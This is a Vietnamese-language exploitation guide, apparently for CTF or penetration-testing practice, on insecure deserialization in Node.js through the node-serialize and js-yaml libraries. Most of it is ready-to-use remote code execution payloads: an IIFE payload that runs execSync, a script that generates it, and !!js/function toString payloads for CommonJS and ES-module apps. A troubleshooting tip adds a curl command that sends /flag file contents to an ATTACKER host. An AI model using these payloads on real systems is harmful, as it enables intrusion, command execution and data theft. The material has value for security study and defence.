# Insecure Deserialization với Node.js

JavaScript không có cơ chế tuần tự hoá đối tượng có sẵn như PHP hay Java, `JSON.parse` thì chỉ dựng ra dữ liệu thuần. Lỗ hổng đến từ các thư viện "thông minh" quá mức: chúng lưu được cả **hàm**, và dựng lại hàm bằng `eval`.

> **Môi trường đã chạy thử:** Node.js 22.24, node-serialize 0.0.4, js-yaml 3.15.3 và 4.3.3.

## Mục lục

- [node-serialize](#node-serialize)
- [js-yaml](#js-yaml)
- [Khi ứng dụng là ES module](#khi-ứng-dụng-là-es-module)
- [Khi không thấy kết quả](#khi-không-thấy-kết-quả)
- [Tham khảo](#tham-khảo)

## node-serialize

Thư viện `node-serialize` ghi hàm thành chuỗi có tiền tố `_$$ND_FUNC$$_`. Khi `unserialize`, nó gặp tiền tố này thì dùng `eval` để dựng lại hàm. Bạn thêm `()` vào cuối thân hàm, biến nó thành một biểu thức gọi hàm ngay lập tức (IIFE), và hàm **chạy luôn** trong lúc dựng:

```json
{"username":"_$$ND_FUNC$$_function(){return require('child_process').execSync('id').toString()}()"}
```

Giá trị trả về của hàm trở thành giá trị của thuộc tính `username`. Ứng dụng in `username` ra trang thì bạn thấy luôn kết quả lệnh (đã thử). Không có `()` thì `username` chỉ là một hàm nằm im, chưa chạy.

Tạo payload bằng chính thư viện cho khỏi sai dấu nháy:

```js
const serialize = require('node-serialize');

const goc = serialize.serialize({
  username: function () { return require('child_process').execSync('id').toString(); }
});
console.log(goc.replace(/}"}$/, '}()"}'));      // thêm () để hàm tự chạy
```

Kết quả in ra (đã thử):

```text
{"username":"_$$ND_FUNC$$_function () { return require('child_process').execSync('id').toString(); }()"}
```

Dấu hiệu nhận biết: cookie là base64 của một chuỗi JSON (bắt đầu bằng `eyJ`), mã nguồn có `require('node-serialize')` và `serialize.unserialize(...)`. Bên trong hàm dùng được `require` vì `eval` chạy ngay trong module của thư viện.

## js-yaml

js-yaml bản 3 có hai hàm đọc: `safeLoad` an toàn, còn `load` hiểu thêm các kiểu riêng của JavaScript, trong đó có `!!js/function`. Kiểu này tạo ra một hàm, nhưng hàm chỉ chạy khi có ai đó gọi nó. Mẹo: đặt hàm vào thuộc tính `toString`. Khi ứng dụng nối đối tượng với chuỗi, JavaScript tự gọi `toString()`:

```yaml
toString: !!js/function "function (){ return process.mainModule.require('child_process').execSync('id').toString() }"
```

Ứng dụng viết `'Xin chao ' + yaml.load(du_lieu)` là lệnh chạy, và kết quả lệnh nằm ngay trong lời chào (đã thử với js-yaml 3.15.3). Bên trong hàm này không có sẵn `require`, vì js-yaml dựng hàm bằng `new Function`, chỉ nhìn thấy biến toàn cục. Do đó phải đi đường vòng qua `process.mainModule.require`.

| Phiên bản | `load` | `safeLoad` |
|---|---|---|
| js-yaml 3.15.3 | **Chạy** | Chặn: `unknown tag !<tag:yaml.org,2002:js/function>` |
| js-yaml 4.3.3 | Chặn, vì `load` đã an toàn | Đã bị xoá khỏi thư viện |

Ngoài nối chuỗi, `toString` còn tự chạy với template string (`` `${obj}` ``), `String(obj)`, hay khi so sánh đối tượng với chuỗi.

## Khi ứng dụng là ES module

Ứng dụng viết theo kiểu `import` (tệp `.mjs` hoặc `"type": "module"` trong `package.json`) thì `process.mainModule` là `undefined`, payload js-yaml ở trên hỏng. Node.js 22 có hàm `process.getBuiltinModule` dùng được ở mọi nơi:

```yaml
toString: !!js/function "function (){ return process.getBuiltinModule('child_process').execSync('id').toString() }"
```

Đã thử trong một ES module với js-yaml 3.15.3: chạy được. Hàm này có từ Node.js 22.3 và 20.16, bản cũ hơn thì không có. node-serialize không bị ảnh hưởng, vì `require` của nó là `require` của chính thư viện.

## Khi không thấy kết quả

- **node-serialize không chạy:** quên `()` ở cuối thân hàm, hoặc JSON hỏng vì dấu nháy kép bên trong hàm. Dùng nháy đơn trong mã JavaScript, hoặc tạo payload bằng chính thư viện như ở trên.
- **Không thấy kết quả lệnh:** dùng `exec` để gửi ra ngoài: `require('child_process').exec('curl ATTACKER/?d=$(cat /flag* | base64 -w0)')`.
- **js-yaml không chạy:** kiểm tra phiên bản (chỉ bản 3 với `load`), và ứng dụng có thực sự dùng đối tượng như chuỗi không. Nếu không, thử đặt hàm vào `valueOf` cho trường hợp ứng dụng làm phép tính với đối tượng (chưa thử).
- **`process.mainModule` không tồn tại:** ứng dụng là ES module, xem mục trên.

## Tham khảo

- [PayloadsAllTheThings: Node Deserialization](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Insecure%20Deserialization/Node.md)
- [OpSecX: Exploiting Node.js deserialization bug for Remote Code Execution](https://opsecx.com/blog/exploiting-node-js-deserialization-bug-for-remote-code-execution)
- [Node.js: process.getBuiltinModule](https://nodejs.org/api/process.html#processgetbuiltinmoduleid)
